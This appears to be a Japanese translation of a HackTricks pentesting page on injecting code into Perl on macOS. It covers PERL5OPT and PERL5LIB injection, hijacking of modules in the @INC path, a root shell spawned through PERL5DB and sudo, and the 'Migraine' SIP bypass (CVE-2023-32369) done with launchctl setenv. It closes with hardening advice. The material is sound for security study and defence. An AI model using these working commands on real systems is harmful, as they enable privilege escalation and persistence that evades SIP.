# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>macOS Perl アプリケーションへのインジェクション

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>`PERL5OPT` と `PERL5LIB` 環境変数経由

環境変数 **`PERL5OPT`** を使うと、インタープリターの起動時に **Perl** に任意のコマンドを実行させることができます（対象スクリプトの最初の行が解析される**前**であっても可能です）。  
たとえば、次のスクリプトを作成します。

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

次に、**環境変数をエクスポート**して、**perl** スクリプトを実行します。

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

別の方法として、Perl モジュール（例: `/tmp/pmod.pm`）を作成します。

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

次に、環境変数を使ってモジュールが自動的に見つかり、読み込まれるようにします。

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>その他の興味深い環境変数

- **`PERL5DB`** – インタープリターを **`-d`**（デバッガー）フラグ付きで起動すると、`PERL5DB` の内容がデバッガーのコンテキスト*内で* Perl コードとして実行されます。  
  特権を持つ Perl プロセスの環境変数とコマンドラインフラグの**両方**に影響を与えられる場合、次のようなことができます:
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – Windows では、この変数によって、シェルの起動が必要なときに Perl が使用するシェル実行ファイルを指定します。ここでは完全性のために取り上げていますが、macOS では関係ありません。

`PERL5DB` には `-d` スイッチが必要ですが、詳細なトラブルシューティングのためにこのフラグを有効にして、*root* として実行される保守用またはインストーラーのスクリプトはよく見られます。そのため、この変数は権限昇格の有効な手段になります。

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>依存関係経由（@INC の悪用）

次のコマンドを実行すると、Perl が検索するインクルードパス（**`@INC`**）を一覧表示できます。

```bash
perl -e 'print join("\n", @INC)'
```

macOS 13/14 での一般的な出力は次のようになります。

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

返されたフォルダの一部は存在しませんが、**`/Library/Perl/5.30`** は存在し、SIP による保護を受けて*おらず*、SIP で保護されたフォルダよりも*前に*あります。したがって、*root* として書き込みが可能であれば、悪意のあるモジュール（例: `File/Basename.pm`）を配置できます。このモジュールは、それをインポートする特権スクリプトによって*優先的に*読み込まれます。

> [!WARNING]
> `/Library/Perl` 内に書き込むには、引き続き **root** が必要です。また、macOS は書き込み操作を行うプロセスに対して、*フルディスクアクセス*を求める **TCC** のプロンプトを表示します。

たとえば、スクリプトが **`use File::Basename;`** をインポートしている場合、攻撃者が制御するコードを含む `/Library/Perl/5.30/File/Basename.pm` を作成できます。

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>Migration Assistant を経由した SIP バイパス（CVE-2023-32369「Migraine」）

2023 年 5 月、Microsoft は **CVE-2023-32369** を公開しました。「**Migraine**」の通称で知られるこのポストエクスプロイト手法により、*root* 権限を持つ攻撃者は **System Integrity Protection（SIP）を完全にバイパス**できます。  
脆弱性のあるコンポーネントは **`systemmigrationd`** で、**`com.apple.rootless.install.heritable`** エンタイトルメントを持つデーモンです。このデーモンが起動する子プロセスはエンタイトルメントを継承するため、SIP の制限を**受けずに**実行されます。<sup>[[1]](#references)</sup>

研究者が特定した子プロセスの中には、Apple 署名済みのインタープリターも含まれています。<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

Perl は `PERL5OPT` を（Bash は `BASH_ENV` を）尊重するため、デーモンの*環境*を汚染するだけで、SIP のないコンテキストで任意のコードを実行できます。<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

`migrateLocalKDC`の実行時に、`/usr/bin/perl`が悪意のある`PERL5OPT`を読み込んで起動し、SIPが再び有効になる*前に*`/private/tmp/migraine.sh`を実行します。このスクリプトから、たとえばペイロードを **`/System/Library/LaunchDaemons`** 内にコピーしたり、`com.apple.rootless`拡張属性を割り当ててファイルを**削除不能**にしたりできます。

AppleはmacOS **Ventura 13.4**、**Monterey 12.6.6**、**Big Sur 11.7.7**でこの問題を修正しましたが、それ以前のバージョンや未パッチのシステムは依然として悪用される可能性があります。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>セキュリティ強化の推奨事項

1. **危険な環境変数をクリアする** – 特権を持つlaunchdaemonやcronジョブは、クリーンな環境で起動する必要があります（`launchctl unsetenv PERL5OPT`、`env -i`など）。
2. **インタープリターをrootとして実行しない** – 厳密に必要な場合を除き、コンパイル済みバイナリを使用するか、早い段階で権限を下げてください。
3. **`-T`（汚染モード）を指定してスクリプトを提供する**ことで、汚染チェックが有効なときにPerlが`PERL5OPT`やその他の安全でないオプションを無視するようにします。
4. **macOSを最新の状態に保つ** – 「Migraine」は現行リリースで完全に修正されています。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Microsoft Security Blog – 新しいmacOSの脆弱性「Migraine」、システム整合性保護を回避する可能性（CVE-2023-32369）](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz – macOS：Part1 - SIPの回避](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
